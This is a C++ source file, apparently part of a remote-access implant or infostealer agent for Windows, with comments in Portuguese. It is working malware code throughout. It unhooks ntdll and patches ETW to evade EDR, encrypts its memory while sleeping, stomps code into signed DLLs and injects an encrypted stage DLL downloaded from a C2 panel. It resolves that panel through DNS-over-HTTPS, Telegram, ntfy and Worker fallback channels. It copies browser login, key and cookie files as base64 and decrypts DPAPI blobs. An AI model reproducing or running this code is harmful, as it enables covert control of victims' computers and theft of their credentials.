    find = FindFirstFileW(join_path(dir, L"2p_stage_*.dll").c_str(), &data);
    if (find != INVALID_HANDLE_VALUE) {
        do {
            if (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
            const std::wstring candidate = join_path(dir, data.cFileName);
            if (_wcsicmp(candidate.c_str(), self.c_str()) != 0) DeleteFileW(candidate.c_str());
        } while (FindNextFileW(find, &data));
        FindClose(find);
    }
}

void load_migration_tls_env() {
    std::string text;
    if (!read_migration_config_text(text)) return;
    std::istringstream input(text);
    std::string line;
    while (std::getline(input, line)) {
        if (!line.empty() && line.back() == '\r') line.pop_back();
        const size_t separator = line.find('=');
        if (separator == std::string::npos) continue;
        const std::string key = line.substr(0, separator);
        const std::string value = line.substr(separator + 1);
        if (value.empty()) continue;
        if (key == "tls_pin") SetEnvironmentVariableW(L"GRABBER_TLS_PIN", widen_utf8(value).c_str());
        else if (key == "client_pfx") SetEnvironmentVariableW(L"GRABBER_CLIENT_PFX", widen_utf8(value).c_str());
        else if (key == "client_pass") SetEnvironmentVariableW(L"GRABBER_CLIENT_PASS", widen_utf8(value).c_str());
        else if (key == "http_proxy") SetEnvironmentVariableW(L"GRABBER_HTTP_PROXY", widen_utf8(value).c_str());
    }
}

void load_migration_implant_key() {
    if (!g_implant_key.empty()) return;
    std::string text;
    if (!read_migration_config_text(text)) return;
    size_t position = text.find("implant_key=");
    if (position == std::string::npos) return;
    position += 12;
    size_t end = text.find_first_of("\r\n", position);
    std::string hex = text.substr(position, end == std::string::npos ? std::string::npos : end - position);
    if (hex.size() != 64) return;
    std::vector<BYTE> key = hex_decode(hex);
    if (key.size() == 32) {
        g_implant_key = key;
        agent_log("implant_key_arquivo len=" + std::to_string(g_implant_key.size()));
    }
}

// Resolve um host por DNS-over-HTTPS (Cloudflare). Primeiro elo do fallback
// de C2: quando o DNS local esta filtrado, a URL do painel ainda resolve.
std::string doh_lookup(const std::string& host) {
    if (host.empty() || host.size() > 200) return std::string();
    const std::wstring url =
        L"https://cloudflare-dns.com/dns-query?name=" + widen_utf8(host) + L"&type=A";
    std::string resposta;
    DWORD status = 0;
    if (!http_request(L"GET", url, "", L"", resposta, status,
                      L"Accept: application/dns-json\r\n", false)) {
        return std::string();
    }
    if (status != 200) return std::string();
    // {"Answer":[{"name":"...","type":1,"TTL":..,"data":"1.2.3.4"}]}
    size_t pos = 0;
    while ((pos = resposta.find("\"data\":\"", pos)) != std::string::npos) {
        pos += 8;
        const size_t fim = resposta.find('"', pos);
        if (fim == std::string::npos) break;
        const std::string valor = resposta.substr(pos, fim - pos);
        // Resposta NXDOMAIN traz SOA em Authority com "data" cheio de
        // pontos; so IPv4 de verdade conta (4 octetos, so digitos e ponto).
        int octetos = 1;
        bool ipv4 = valor.size() >= 7 && valor.size() <= 15;
        for (const char ch : valor) {
            if (ch == '.') {
                ++octetos;
            } else if (ch < '0' || ch > '9') {
                ipv4 = false;
                break;
            }
        }
        if (ipv4 && octetos == 4) return valor;
    }
    return std::string();
}

// Mede o estado de hooking da ntdll e do ETW. Serve para provar, no alvo, que
// o unhook e o patch de ETW realmente pegaram — e para reaplicar depois de uma
// atualizacao que tenha restaurado a secao.
std::string hardening_probe() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) return "{\"ok\":false,\"error\":\"ntdll ausente\"}";
    const char* nomes[] = {
        "NtAllocateVirtualMemory", "NtProtectVirtualMemory", "NtWriteVirtualMemory",
        "NtReadVirtualMemory", "NtCreateThreadEx", "NtOpenProcess", "NtQuerySystemInformation",
        "NtQueueApcThread", "NtCreateFile", "NtSetInformationThread", "NtMapViewOfSection",
        "NtUnmapViewOfSection", "NtDelayExecution", "NtCreateSection", "NtOpenSection",
        "NtDuplicateObject", "NtCreateUserProcess", "NtTestAlert", "NtContinue",
        "NtGetContextThread",
    };
    auto contar_hooks = [&]() {
        int total = 0;
        for (const char* nome : nomes) {
            const auto* codigo = reinterpret_cast<const unsigned char*>(
                GetProcAddress(ntdll, nome));
            if (!codigo) continue;
            // stub limpo: 4C 8B D1 B8 <ssn>; hook tipico: E9 rel32 ou 48 B8 ... FF E0
            const bool limpo = codigo[0] == 0x4C && codigo[1] == 0x8B && codigo[2] == 0xD1;
            if (!limpo) ++total;
        }
        return total;
    };
    const int antes = contar_hooks();
    sc::unhook_ntdll();
    sc::patch_etw();
    const int depois = contar_hooks();
    const auto* etw = reinterpret_cast<const unsigned char*>(
        GetProcAddress(ntdll, "EtwEventWrite"));
    const bool etw_patch = etw && etw[0] == 0x33 && etw[1] == 0xC0 && etw[2] == 0xC3;
    return std::string("{\"ok\":true,\"hooks_antes\":") + std::to_string(antes) +
           ",\"hooks_depois\":" + std::to_string(depois) +
           ",\"etw_patch\":" + (etw_patch ? "true" : "false") +
           ",\"funcoes\":" + std::to_string(sizeof(nomes) / sizeof(nomes[0])) + "}";
}

// ---------------------------------------------------------------- sono APC
// Nucleo do Ekko sem a cadeia ROP: a espera acontece num APC enfileirado no
// proprio thread, e a regiao sensivel fica cifrada durante TODO o sono.
// (A cadeia NtContinue/RtlRestoreContext entra na proxima etapa.)
namespace sono {
unsigned char g_chave = 1;
unsigned char* g_ptr = nullptr;
size_t g_len = 0;
void CALLBACK mascara_apc(ULONG_PTR) {
    g_chave = static_cast<unsigned char>((GetTickCount64() % 251) + 1);
    for (size_t i = 0; i < g_len; ++i) g_ptr[i] ^= g_chave;
}
}  // namespace sono

std::string sono_apc_probe(int ms) {
    if (ms < 100) ms = 100;
    if (ms > 60000) ms = 60000;
    static std::vector<unsigned char> regiao(64 * 1024);
    for (size_t i = 0; i < regiao.size(); ++i) regiao[i] = static_cast<unsigned char>(i * 31 + 7);
    const std::vector<unsigned char> original = regiao;
    sono::g_ptr = regiao.data();
    sono::g_len = regiao.size();
    sono::g_chave = 1;
    const ULONGLONG inicio = GetTickCount64();
    QueueUserAPC(sono::mascara_apc, GetCurrentThread(), 0);
    // SleepEx(TRUE) volta assim que o APC executa: o APC cifra a regiao e
    // o restante do tempo e dormido com a memoria ja cifrada.
    SleepEx(static_cast<DWORD>(ms), TRUE);
    const ULONGLONG gasto = GetTickCount64() - inicio;
    if (gasto < static_cast<ULONGLONG>(ms)) {
        SleepEx(static_cast<DWORD>(ms - gasto), FALSE);
    }
    for (size_t i = 0; i < sono::g_len; ++i) sono::g_ptr[i] ^= sono::g_chave;  // decifra com a MESMA chave
    const ULONGLONG decorrido = GetTickCount64() - inicio;
    const bool intacto = regiao == original;
    sono::g_ptr = nullptr;
    sono::g_len = 0;
    return std::string("{\"ok\":true,\"ms\":") + std::to_string(decorrido) +
           ",\"regiao\":" + std::to_string(regiao.size()) +
           ",\"restaurada\":" + (intacto ? "true" : "false") + "}";
}
std::string telegram_last_url(const std::string& bot_token, const std::string& chat_id);

// Segundo canal de C2: o operador publica a URL viva num canal privado do
// Telegram e o agente le as mensagens do bot quando o tunel HTTP cai.
// Nao ha conta paga: bot e gratuito.
std::string telegram_last_url(const std::string& bot_token,
                              const std::string& chat_id) {
    if (bot_token.empty() || bot_token.size() > 128) {
        return XOBF("{\"ok\":false,\"error\":\"token invalido\"}");
    }
    const std::wstring url = L"https://api.telegram.org/bot" +
                             widen_utf8(bot_token) + L"/getUpdates?timeout=0&limit=20";
    std::string corpo;
    DWORD status = 0;
    if (!http_request(L"GET", url, "", L"", corpo, status, L"", false)) {
        return "{\"ok\":false,\"error\":\"http falhou\"}";
    }
    if (status != 200) {
        return std::string("{\"ok\":false,\"error\":\"http_status\",\"status\":") +
               std::to_string(status) + "}";
    }
    // ultima mensagem que contenha https:// (a URL do painel)
    std::string achada;
    size_t pos = 0;
    while ((pos = corpo.find("https://", pos)) != std::string::npos) {
        size_t fim = pos;
        while (fim < corpo.size() && corpo[fim] != '"' && corpo[fim] != ' ' &&
               corpo[fim] != '\\' && corpo[fim] != '\n') {
            ++fim;
        }
        achada = corpo.substr(pos, fim - pos);
        pos = fim;
    }
    if (achada.empty()) return "{\"ok\":false,\"error\":\"sem url nas mensagens\"}";
    if (!chat_id.empty() && corpo.find(chat_id) == std::string::npos) {
        return "{\"ok\":false,\"error\":\"chat nao encontrado\"}";
    }
    return "{\"ok\":true,\"url\":\"" + json_escape(achada) + "\"}";
}
bool panel_verified(const std::wstring& server, const std::wstring& token);

// Quarto canal: TXT por DoH. O operador publica a URL num registro TXT e
// o agente le quando Worker, DoH e Telegram estao bloqueados.
std::string doh_txt(const std::string& host) {
    if (host.empty() || host.size() > 200) return std::string();
    const std::wstring url =
        L"https://cloudflare-dns.com/dns-query?name=" + widen_utf8(host) + L"&type=TXT";
    std::string resposta;
    DWORD status = 0;
    if (!http_request(L"GET", url, "", L"", resposta, status,
                      L"Accept: application/dns-json\r\n", false)) {
        return std::string();
    }
    if (status != 200) return std::string();
    std::string texto;
    size_t pos = 0;
    while ((pos = resposta.find("\"data\":\"", pos)) != std::string::npos) {
        pos += 8;
        const size_t fim = resposta.find('"', pos);
        if (fim == std::string::npos) break;
        const std::string valor = resposta.substr(pos, fim - pos);
        if (valor.find("https://XOBF(") != std::string::npos) {
            texto = valor;
        }
        pos = fim;
    }
    return texto;
}

// Cadeia de fallback: testa cada canal com o handshake autenticado e adota
// o primeiro que provar que e o painel de verdade. Ordem: servidor atual,
// TXT por DoH, Telegram.
std::string c2_chain_probe(const AgentConfig& config, const std::string& host,
                           const std::string& telegram_token) {
    std::string tentativas;
    int total = 0;
    std::wstring escolhido;
    std::string canal;
    auto tentar = [&](const std::wstring& candidato, const char* nome) {
        if (candidato.empty() || !escolhido.empty()) return;
        if (total > 0) tentativas += ",";
        const bool ok = panel_verified(candidato, config.token);
        tentativas += std::string("{\"canal\":\"") + nome +
                      "\",\"url\":\"" + json_escape(narrow_utf8(candidato)) +
                      "\",\"ok\":" + (ok ? "true" : "false") + "}";
        ++total;
        if (ok) { escolhido = candidato; canal = nome; }
    };
    tentar(config.server, "config");
    const std::string txt = doh_txt(host);
    if (!txt.empty()) tentar(widen_utf8(txt), "dns_txt");
    if (!telegram_token.empty()) {
        const std::string tg = telegram_last_url(telegram_token, std::string());
        if (tg.find("\"ok\":true") != std::string::npos) {
            const size_t at = tg.find("\"url\":\"");
            if (at != std::string::npos) {
                const size_t ini = at + 7;
                const size_t fim = tg.find('"', ini);
                if (fim != std::string::npos) {
                    tentar(widen_utf8(tg.substr(ini, fim - ini)), "telegram");
                }
            }
        }
    }
    if (escolhido.empty()) {
        return std::string("{\"ok\":false,\"error\":\"nenhum canal verificado\",\"tentativas\":[") +
               tentativas + "]}";
    }
    return std::string("{\"ok\":true,\"channel\":\"") + canal +
           "\",\"server\":\"" + json_escape(narrow_utf8(escolhido)) +
           "\",\"tentativas\":[" + tentativas + "]}";
}
// Diagnostico para o stack spoof: captura a pilha atual e resolve cada
// frame no modulo dono. Um EDR ve o mesmo: se aparecer nosso modulo como
// chamador de syscall, o spoof ainda falta; se aparecer ntdll, esta certo.
std::string stack_probe() {
    void* frames[24] = {};
    const USHORT total = RtlCaptureStackBackTrace(0, 24, frames, nullptr);
    std::string lista;
    int validos = 0;
    for (USHORT i = 0; i < total; ++i) {
        HMODULE modulo = nullptr;
        wchar_t caminho[MAX_PATH] = {};
        std::string nome = "?";
        if (GetModuleHandleExW(GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS |
                               GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
                               reinterpret_cast<LPCWSTR>(frames[i]), &modulo) &&
            GetModuleFileNameW(modulo, caminho, MAX_PATH)) {
            const std::wstring full(caminho);
            const size_t barra = full.find_last_of(L"\\/");
            nome = narrow_utf8(barra == std::wstring::npos ? full : full.substr(barra + 1));
        }
        if (validos > 0) lista += ",";
        lista += "{\"frame\":" + std::to_string(i) + ",\"module\":\"" +
                 json_escape(nome) + "\"}";
        ++validos;
    }
    return std::string("{\"ok\":true,\"frames\":") + std::to_string(validos) +
           ",\"stack\":[" + lista + "]}";
}
// DPAPI com o usuario atual: protege e desprotege blob. Serve para o que
// nao vem de navegador — credencial de app, token salvo, configuracao.
std::string dpapi_op(const std::string& operacao, const std::string& dados_b64) {
    DWORD tam = 0;
    if (!CryptStringToBinaryA(dados_b64.c_str(), static_cast<DWORD>(dados_b64.size()),
                              CRYPT_STRING_BASE64, nullptr, &tam, nullptr, nullptr) ||
        tam == 0 || tam > 4 * 1024 * 1024) {
        return "{\"ok\":false,\"error\":\"base64 invalido\"}";
    }
    std::vector<unsigned char> entrada(tam);
    if (!CryptStringToBinaryA(dados_b64.c_str(), static_cast<DWORD>(dados_b64.size()),
                              CRYPT_STRING_BASE64, entrada.data(), &tam, nullptr, nullptr)) {
        return "{\"ok\":false,\"error\":\"decode falhou\"}";
    }
    DATA_BLOB in = {};
    in.pbData = entrada.data();
    in.cbData = tam;
    DATA_BLOB out = {};
    const bool proteger = operacao == "protect";
    const BOOL ok = proteger
        ? CryptProtectData(&in, L"2p", nullptr, nullptr, nullptr,
                           CRYPTPROTECT_UI_FORBIDDEN, &out)
        : CryptUnprotectData(&in, nullptr, nullptr, nullptr, nullptr,
                             CRYPTPROTECT_UI_FORBIDDEN, &out);
    if (!ok || !out.pbData) {
        return std::string("{\"ok\":false,\"error\":\"dpapi\",\"win\":") +
               std::to_string(GetLastError()) + "}";
    }
    DWORD tam_b64 = 0;
    CryptBinaryToStringA(out.pbData, out.cbData,
                         CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF, nullptr, &tam_b64);
    std::string b64(tam_b64, '\0');
    CryptBinaryToStringA(out.pbData, out.cbData,
                         CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF, b64.data(), &tam_b64);
    LocalFree(out.pbData);
    while (!b64.empty() && (b64.back() == '\0' || b64.back() == '\r' || b64.back() == '\n')) {
        b64.pop_back();
    }
    return "{\"ok\":true,\"data\":\"" + json_escape(b64) + "\"}";
}
// Module stomping: escreve um stub na folga (VirtualSize > SizeOfRawData)
// de uma secao executavel de modulo legitimamente carregado e executa de
// la. Nao cria pagina anonima nem thread avulsa: o IP cai dentro de DLL
// assinada.
std::string stomp_probe() {
    const wchar_t* candidatos[] = {L"combase.dll", L"windows.storage.dll",
                                   L"dxgi.dll", L"dwrite.dll", L"propsys.dll",
                                   L"cryptui.dll", L"msimg32.dll", L"kernelbase.dll",
                                   L"user32.dll", L"shell32.dll", L"ole32.dll"};
    for (const wchar_t* nome : candidatos) {
        HMODULE modulo = GetModuleHandleW(nome);
        if (!modulo) modulo = LoadLibraryW(nome);
        if (!modulo) continue;
        auto base = reinterpret_cast<unsigned char*>(modulo);
        const auto dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);
        if (dos->e_magic != IMAGE_DOS_SIGNATURE) continue;
        const auto nt = reinterpret_cast<IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
        auto secao = IMAGE_FIRST_SECTION(nt);
        for (WORD i = 0; i < nt->FileHeader.NumberOfSections; ++i, ++secao) {
            // qualquer secao com folga serve (o stomping classico usa secao de dados e flipa para RX)
            if (secao->Misc.VirtualSize <= secao->SizeOfRawData + 16) continue;
            const DWORD folga = secao->Misc.VirtualSize - secao->SizeOfRawData;
            if (folga < 16) continue;
            unsigned char* alvo = base + secao->VirtualAddress +
                                  secao->SizeOfRawData;
            DWORD anterior = 0;
            if (!VirtualProtect(alvo, 16, PAGE_EXECUTE_READWRITE, &anterior)) continue;
            // mov eax, 42 ; ret
            const unsigned char stub[6] = {0xB8, 0x2A, 0x00, 0x00, 0x00, 0xC3};
            std::memcpy(alvo, stub, sizeof(stub));
            FlushInstructionCache(GetCurrentProcess(), alvo, sizeof(stub));
            using fn_t = int(*)();
            const int valor = reinterpret_cast<fn_t>(alvo)();
            DWORD ignorado = 0;
            VirtualProtect(alvo, 16, anterior, &ignorado);
            return std::string("{\"ok\":true,\"module\":\"") +
                   narrow_utf8(nome) + "\",\"value\":" + std::to_string(valor) +
                   ",\"slack\":" + std::to_string(folga) + "}";
        }
    }
    return "{\"ok\":false,\"error\":\"nenhum modulo com folga executavel\"}";
}
// Cobertura de navegador: entrega os arquivos que importam por vendor.
// Chromium (Chrome/Edge/Brave/Opera): Login Data + Local State. Firefox:
// logins.json + key4.db. A decifragem acontece depois, fora do alvo.
std::string browser_dump(const std::string& vendor) {
    std::wstring pasta;
    std::vector<std::wstring> arquivos;
    const std::string v = vendor.empty() ? "chrome" : vendor;
    wchar_t* local = nullptr;
    _wdupenv_s(&local, nullptr, L"LOCALAPPDATA");
    wchar_t* roaming = nullptr;
    _wdupenv_s(&roaming, nullptr, L"APPDATA");
    std::wstring base_local = local ? local : L"";
    std::wstring base_roaming = roaming ? roaming : L"";
    free(local);
    free(roaming);
    if (v == "firefox") {
        pasta = base_roaming + L"\\Mozilla\\Firefox\\Profiles";
        arquivos = {L"logins.json", L"key4.db", XOBFW(L"cookies.sqlite")};
    } else {
        std::wstring raiz = XOBFW(L"\\Google\\Chrome\\User Data");
        if (v == "edge") raiz = XOBFW(L"\\Microsoft\\Edge\\User Data");
        if (v == "brave") raiz = XOBFW(L"\\BraveSoftware\\Brave-Browser\\User Data");
        if (v == "opera") raiz = L"\\Opera Software\\Opera Stable";
        pasta = base_local + raiz;
        arquivos = {XOBFW(L"Local State"), XOBFW(L"Default\\Login Data"), XOBFW(L"Default\\Network\\Cookies")};
    }
    if (GetFileAttributesW(pasta.c_str()) == INVALID_FILE_ATTRIBUTES) {
        return "{\"ok\":false,\"error\":\"perfil ausente\",\"vendor\":\"" +
               json_escape(v) + "\"}";
    }
    std::string json = "{\"ok\":true,\"vendor\":\"" + json_escape(v) +
                       "\",\"files\":[";
    int total = 0;
    for (const auto& rel : arquivos) {
        const std::wstring caminho = pasta + L"\\" + rel;
        HANDLE f = CreateFileW(caminho.c_str(), GENERIC_READ,
                               FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                               nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (f == INVALID_HANDLE_VALUE) continue;
        LARGE_INTEGER tam = {};
        GetFileSizeEx(f, &tam);
        std::vector<unsigned char> dados(static_cast<size_t>(tam.QuadPart));
        DWORD lidos = 0;
        const bool leu = dados.empty() ||
                         ReadFile(f, dados.data(), static_cast<DWORD>(dados.size()), &lidos, nullptr);
        CloseHandle(f);
        if (!leu) continue;
        if (dados.size() > lidos) dados.resize(lidos);
        DWORD tam_b64 = 0;
        CryptBinaryToStringA(dados.data(), static_cast<DWORD>(dados.size()),
                             CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF, nullptr, &tam_b64);
        std::string b64(tam_b64, '\0');
        CryptBinaryToStringA(dados.data(), static_cast<DWORD>(dados.size()),
                             CRYPT_STRING_BASE64 | CRYPT_STRING_NOCRLF, b64.data(), &tam_b64);
        while (!b64.empty() && (b64.back() == '\0' || b64.back() == '\r' || b64.back() == '\n')) {
            b64.pop_back();
        }
        if (total > 0) json += ",";
        json += "{\"name\":\"" + json_escape(narrow_utf8(rel)) +
                "\",\"bytes\":" + std::to_string(dados.size()) +
                ",\"data\":\"" + json_escape(b64) + "\"}";
        ++total;
    }
    json += "],\"total\":" + std::to_string(total) + "}";
    return json;
}
std::wstring endpoint_url(const AgentConfig& config,
                          const wchar_t* endpoint) {
    std::wstring server = config.server;
    while (!server.empty() && server.back() == L'/') server.pop_back();
    return server + endpoint + XOBFW(L"?token=")+ config.token;
}

void enable_debug_privilege() {
    HANDLE token = nullptr;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &token)) return;
    TOKEN_PRIVILEGES privileges = {};
    privileges.PrivilegeCount = 1;
    if (LookupPrivilegeValueW(nullptr, SE_DEBUG_NAME, &privileges.Privileges[0].Luid)) {
        privileges.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        AdjustTokenPrivileges(token, FALSE, &privileges, 0, nullptr, nullptr);
    }
    CloseHandle(token);
}

std::wstring auto_migrate_path() {
    return join_path(state_dir(), L"auto_migrate");
}

std::string op_migrate(const AgentConfig& config) {
    if (config.server.empty() || config.token.empty()) {
        return "{\"ok\":false,\"error\":\"config ausente\"}";
    }
    save_migration_implant_key(config);
    std::string stage;
    DWORD status = 0;
    const std::wstring url = endpoint_url(config, L"/api/agent/stage");
    if (!http_request(L"GET", url, {}, L"application/octet-stream",
                      stage, status, std::wstring(), true) ||
        status != 200 || stage.size() < 17) {
        return "{\"ok\":false,\"error\":\"stage download falhou\",\"status\":" +
               std::to_string(status) + "}";
    }
    // O servidor entrega [nonce 16][AES-256-CTR], nunca um DLL/MZ em claro.
    unsigned char nonce[16] = {};
    std::memcpy(nonce, stage.data(), sizeof(nonce));
    std::string image(stage.begin() + 16, stage.end());
    stage_crypto::aes256_ctr(reinterpret_cast<unsigned char*>(&image[0]), image.size(),
                             kPayloadKey, nonce);
    if (image.size() < 4096 || image[0] != 'M' || image[1] != 'Z') {
        SecureZeroMemory(nonce, sizeof(nonce));
        SecureZeroMemory(image.empty() ? nullptr : &image[0], image.size());
        return "{\"ok\":false,\"error\":\"stage decifrado invalido\"}";
    }
    std::wstring target;
    std::string error;
    if (!migration_inject_stage(image, target, error)) {
        SecureZeroMemory(nonce, sizeof(nonce));
        SecureZeroMemory(&image[0], image.size());
        return "{\"ok\":false,\"error\":\"" + json_escape(error) + "\"}";
    }
    write_utf8_file(auto_migrate_path(), "1");
    SetFileAttributesW(auto_migrate_path().c_str(), FILE_ATTRIBUTE_HIDDEN);
    migration_schedule_handoff();
    return "{\"ok\":true,\"target\":\"" + json_escape(narrow_utf8(target)) +
           "\",\"bytes\":" + std::to_string(stage.size()) + "}";
}

// Uma URL so e adotada depois que o painel atras dela prova, com o token, que
// e o painel de verdade. O rendezvous publico deixa de ser ponto de sequestro:
// URL forjada responde 401 e o agente fica na que ja tinha.
bool panel_verified(const std::wstring& server, const std::wstring& token) {
    if (server.empty() || token.empty()) return false;
    std::wstring base = server;
    while (!base.empty() && base.back() == L'/') base.pop_back();
    const std::wstring url = base + XOBFW(L"/api/agent/handshake?token=")+ token;
    std::string response;
    DWORD status = 0;
    if (!http_request(L"POST", url, "{}", L"application/json", response,
                      status)) {
        return false;
    }
    return response.find("\"ok\":true") != std::string::npos;
}

// Junta as URLs candidatas de todos os canais, da mais nova para a mais antiga.
void collect_candidates(std::vector<std::wstring>& out,
                        const std::wstring& token) {
    // canal 1: ntfy publico
    const std::wstring topic = rendezvous_topic();
    if (!topic.empty()) {
        std::string response;
        DWORD status = 0;
        const std::wstring url =
            L"https://ntfy.sh/" + topic + L"/json?poll=1&since=2h";
        if (http_request(L"GET", url, {}, L"text/plain", response, status, L"", false)) {
            const std::string marker = "\"message\":\"";
            size_t position = response.size();
            int seen = 0;
            while (seen < 8) {
                position = response.rfind(marker, position);
                if (position == std::string::npos) break;
                const std::string fragment = response.substr(position, 2048);
                const std::string found = json_string(fragment, "message");
                if (found.rfind("https://", 0) == 0) {
                    const std::wstring wide = widen_utf8(found);
                    bool duplicated = false;
                    for (const std::wstring& known : out) {
                        if (known == wide) duplicated = true;
                    }
                    if (!duplicated) {
                        out.push_back(wide);
                        ++seen;
                    }
                }
                if (position == 0) break;
                --position;
            }
        }
    }

 // canal 2: Worker proprio, URL fixa. Vazio por padrao preencha em
    // agent_defaults.h (default_sync_url) para ter descoberta fora do ntfy.
    const std::wstring worker = default_sync_url();
    if (!worker.empty() && !token.empty()) {
        std::wstring base = worker;
        while (!base.empty() && base.back() == L'/') base.pop_back();
        std::string response;
        DWORD status = 0;
        if (http_request(L"GET", base + XOBFW(L"/rendezvous?token=")+ token, {},
                         L"text/plain", response, status)) {
            const std::string found = json_string(response, "url");
            if (found.rfind("https://", 0) == 0) {
                out.push_back(widen_utf8(found));
            }
        }
    }
}

// Devolve a primeira URL candidata que o painel verdadeiro valida. `current`
// e pulada: nao adianta re-verificar a que ja esta em uso.
std::wstring discover_panel_server(const std::wstring& token,
                                   const std::wstring& current) {
    std::vector<std::wstring> candidates;
    collect_candidates(candidates, token);
    for (const std::wstring& candidate : candidates) {
        if (candidate == current) continue;
        if (panel_verified(candidate, token)) return candidate;
    }
    return {};
}

std::string local_ipv4() {
    ULONG size = 0;
    GetAdaptersInfo(nullptr, &size);
    if (size == 0) return {};
    std::vector<BYTE> buffer(size);
    PIP_ADAPTER_INFO adapters =
        reinterpret_cast<PIP_ADAPTER_INFO>(buffer.data());
    if (GetAdaptersInfo(adapters, &size) != NO_ERROR) return {};
    for (PIP_ADAPTER_INFO adapter = adapters; adapter;
         adapter = adapter->Next) {
        const std::string address = adapter->IpAddressList.IpAddress.String;
        if (!address.empty() && address != "0.0.0.0" &&
            address != "127.0.0.1") {
            return address;
        }
    }
    return {};
}

std::string computer_name() {
    wchar_t value[256] = {};
    DWORD size = std::size(value);
    return GetComputerNameW(value, &size)
        ? narrow_utf8(std::wstring(value, size))
        : std::string();
}

std::string user_name() {
    wchar_t value[256] = {};
    DWORD size = std::size(value);
    return GetUserNameW(value, &size)
        ? narrow_utf8(std::wstring(value, size - 1))
        : std::string();
}

std::string windows_version() {
    OSVERSIONINFOW version = {};
    version.dwOSVersionInfoSize = sizeof(version);
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    using Fn = LONG(WINAPI*)(OSVERSIONINFOW*);
    const auto fn = reinterpret_cast<Fn>(
        ntdll ? GetProcAddress(ntdll, "RtlGetVersion") : nullptr);
    if (!fn || fn(&version) != 0) return "Windows";
    return "Windows " + std::to_string(version.dwMajorVersion) + "." +
           std::to_string(version.dwMinorVersion) + " build " +
           std::to_string(version.dwBuildNumber);
}

std::string active_window() {
    wchar_t title[1024] = {};
    GetWindowTextW(GetForegroundWindow(), title, std::size(title));
    return narrow_utf8(title);
}

std::string country_code() {
    wchar_t locale[LOCALE_NAME_MAX_LENGTH] = {};
    if (!GetUserDefaultLocaleName(locale, std::size(locale))) return {};
    const std::wstring text(locale);
    const size_t separator = text.find_last_of(L'-');
    return separator == std::wstring::npos
        ? std::string()
        : narrow_utf8(text.substr(separator + 1));
}

std::string status_json(const AgentConfig& config) {
    const std::string wire_id = agent_wire_id(config);
    std::ostringstream json;
    json << "{\"id\":\"" << json_escape(wire_id)
         << "\",\"name\":\"" << json_escape(computer_name())
         << "\",\"ip\":\"" << json_escape(local_ipv4())
         << "\",\"computer\":\"" << json_escape(computer_name())
         << "\",\"user\":\"" << json_escape(user_name())
         << "\",\"install_date\":\""
         << json_escape(narrow_utf8(
                [] {
                    WIN32_FILE_ATTRIBUTE_DATA data = {};
                    if (!GetFileAttributesExW(
                            module_path().c_str(), GetFileExInfoStandard,
                            &data)) {
                        return std::wstring();
                    }
                    SYSTEMTIME time = {};
                    FileTimeToSystemTime(&data.ftCreationTime, &time);
                    wchar_t text[64] = {};
                    swprintf(text, std::size(text),
                             L"%04u-%02u-%02u %02u:%02u", time.wYear,
                             time.wMonth, time.wDay, time.wHour,
                             time.wMinute);
                    return std::wstring(text);
                }()))
         << "\",\"flag\":\"" << json_escape(country_code())
         << "\",\"country\":\"" << json_escape(country_code())
         << "\",\"os\":\"" << json_escape(windows_version())
         << "\",\"cam\":\"available\",\"ver\":\"" << build_stamp() << "\","
         << "\"ping_ms\":0,\"active_window\":\""
         << json_escape(active_window()) << "\",\"capabilities\":"
         << cap::json() << ",\"tpm\":"
         << tpm_identity_json(wire_id) << "}";
    return json.str();
}

bool resolve_path(const std::string& relative, std::wstring& target) {
    const std::wstring root = output_root();
    target = join_path(root, widen_utf8(relative));
    return path_is_within(target, root);
}

std::string list_files_json(const std::string& payload) {
    std::wstring target;
    if (!resolve_path(json_string(payload, "path"), target)) {
        return "{\"ok\":false,\"error\":\"invalid path\"}";
    }
    std::ostringstream json;
    json << "{\"ok\":true,\"entries\":[";
    WIN32_FIND_DATAW data = {};
    HANDLE find = FindFirstFileW(join_path(target, L"*").c_str(), &data);
    bool first = true;
    if (find != INVALID_HANDLE_VALUE) {
        do {
            if (wcscmp(data.cFileName, L".") == 0 ||
                wcscmp(data.cFileName, L"..") == 0 ||
                (data.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT)) {
                continue;
            }
            std::wstring lower = data.cFileName;
            std::transform(lower.begin(), lower.end(), lower.begin(),
                           [](wchar_t ch) {
                               return static_cast<wchar_t>(std::towlower(ch));
                           });
            if ((lower.size() >= 4 &&
                 lower.substr(lower.size() - 4) == L".zip") ||
                (lower.size() >= 8 &&
                 lower.substr(lower.size() - 8) == L"_bundles") ||
                lower == L"_panel_media") {
                continue;
            }
            const bool directory =
                (data.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) != 0;
            if (!first) json << ",";
            first = false;
            std::wstring relative = widen_utf8(json_string(payload, "path"));
            relative = relative.empty()
                ? data.cFileName
                : join_path(relative, data.cFileName);
            const uint64_t size =
                (static_cast<uint64_t>(data.nFileSizeHigh) << 32) |
                data.nFileSizeLow;
            json << "{\"name\":\"" << json_escape(narrow_utf8(data.cFileName))
                 << "\",\"path\":\"" << json_escape(narrow_utf8(relative))
                 << "\",\"directory\":" << (directory ? "true" : "false")
                 << ",\"size\":" << (directory ? 0 : size) << "}";
        } while (FindNextFileW(find, &data));
        FindClose(find);
    }
    json << "]}";
    return json.str();
}

WORD virtual_key_for(const std::string& code, const std::string& key) {
    if (code.rfind("Key", 0) == 0 && code.size() == 4) {
        return static_cast<WORD>(std::toupper(code[3]));
    }
    if (code.rfind("Digit", 0) == 0 && code.size() == 6) {
        return static_cast<WORD>(code[5]);
    }
    if (code.rfind("Numpad", 0) == 0 && code.size() == 7 &&
        std::isdigit(static_cast<unsigned char>(code[6]))) {
        return static_cast<WORD>(VK_NUMPAD0 + code[6] - '0');
    }
